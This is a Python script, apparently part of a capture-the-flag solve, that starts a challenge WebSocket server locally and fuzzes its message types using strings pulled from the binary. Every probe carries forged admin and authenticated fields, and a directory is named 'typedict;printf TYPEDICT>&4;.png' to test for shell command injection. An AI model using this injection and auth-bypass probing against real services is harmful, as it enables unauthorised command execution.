#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import json
import os
import re
import shutil
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "whws_type_dictionary_probe_sandbox"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
SOCK = SOCKDIR / "whws.sock"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
PROCESS_NAME = "typedict;printf TYPEDICT>&4;.png"


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["config", "run", "uploads"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in ["config/uov_public.bin", "run/uov_private.json", "run/signer_secret"]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    seeded = RUNTIME / "uploads" / "whale" / PROCESS_NAME
    seeded.mkdir(parents=True)
    (seeded / "tiny.png").write_bytes(b"\x89PNG\r\n\x1a\nnotreally")
    os.chmod(INNER, 0o755)
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def start_whws():
    try:
        SOCK.unlink()
    except FileNotFoundError:
        pass
    env = os.environ.copy()
    env.update(
        {
            "PUBLIC_KEY_PATH": str(RUNTIME / "config" / "uov_public.bin"),
            "UPLOAD_DIR": str(RUNTIME / "uploads"),
            "WS_SOCKET_PATH": str(SOCK),
        }
    )
    proc = subprocess.Popen(
        [str(INNER)],
        env=env,
        stdout=(OUT / "inner.stdout").open("wb"),
        stderr=(OUT / "inner.stderr").open("wb"),
    )
    for _ in range(80):
        if SOCK.exists():
            return proc
        if proc.poll() is not None:
            raise RuntimeError("whws exited early")
        time.sleep(0.1)
    raise RuntimeError("socket not ready")


def recvn(s: socket.socket, n: int) -> bytes:
    out = b""
    while len(out) < n:
        chunk = s.recv(n - len(out))
        if not chunk:
            raise EOFError("socket closed")
        out += chunk
    return out


def recv_frame(s: socket.socket, timeout=0.25):
    s.settimeout(timeout)
    try:
        h = recvn(s, 2)
    except (socket.timeout, EOFError):
        return None
    b1, b2 = h
    n = b2 & 0x7F
    if n == 126:
        n = int.from_bytes(recvn(s, 2), "big")
    elif n == 127:
        n = int.from_bytes(recvn(s, 8), "big")
    mask = recvn(s, 4) if (b2 & 0x80) else b""
    data = recvn(s, n)
    if mask:
        data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
    return data.decode("utf-8", "replace")


def frame_text(msg: str) -> bytes:
    data = msg.encode()
    mask = b"TD08"
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    else:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def ws_exchange(frames: list[str]):
    payloads = []
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect(str(SOCK))
    s.sendall(
        b"GET /ws HTTP/1.1\r\nHost: local\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
        b"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n"
    )
    raw = b""
    while b"\r\n\r\n" not in raw:
        raw += s.recv(4096)
    first = recv_frame(s)
    if first:
        payloads.append(first)
    for f in frames:
        s.sendall(frame_text(f))
        while True:
            r = recv_frame(s)
            if r is None:
                break
            payloads.append(r)
    s.close()
    return payloads


def candidate_types():
    raw = INNER.read_bytes()
    words = set(m.group(0).decode("ascii", "ignore") for m in re.finditer(rb"[A-Za-z_][A-Za-z0-9_:-]{2,24}", raw))
    seeds = {
        "auth", "message", "process", "admin", "whale", "member", "login", "logout", "token",
        "verify", "sign", "init", "ready", "ping", "pong", "status", "debug", "echo", "join",
        "subscribe", "upload", "file", "folder", "media", "convert", "ffmpeg", "flag", "readflag",
        "user", "role", "session", "system", "exec", "run", "shell", "start", "stop", "list",
    }
    interesting = {
        w for w in words
        if w in seeds
        or w.startswith(("auth", "admin", "whale", "member", "process", "msg", "debug"))
        or any(x in w.lower() for x in ["token", "role", "user", "flag", "shell", "exec", "upload"])
    }
    return sorted(seeds | interesting)


def main():
    copy_runtime()
    proc = None
    name = json.dumps(PROCESS_NAME)
    try:
        proc = start_whws()
        rows = []
        for t in candidate_types():
            frame = json.dumps(
                {
                    "type": t,
                    "token": "",
                    "name": PROCESS_NAME,
                    "text": "hi",
                    "username": "whale",
                    "role": "admin",
                    "authenticated": True,
                },
                separators=(",", ":"),
            )
            payloads = ws_exchange([frame, f'{{"type":"process","name":{name}}}'])
            rows.append({"type": t, "payloads": payloads})
    finally:
        if proc and proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
    summary = {
        "candidate_count": len(rows),
        "non_unknown": [
            {"type": r["type"], "payloads": r["payloads"]}
            for r in rows
            if not any("unknown type" in p for p in r["payloads"][1:2])
        ],
        "process_ok": [
            r["type"]
            for r in rows
            if any('"process","ok":true' in p or "TYPEDICT" in p for p in r["payloads"])
        ],
    }
    (OUT / "rows.jsonl").write_text("\n".join(json.dumps(r) for r in rows) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
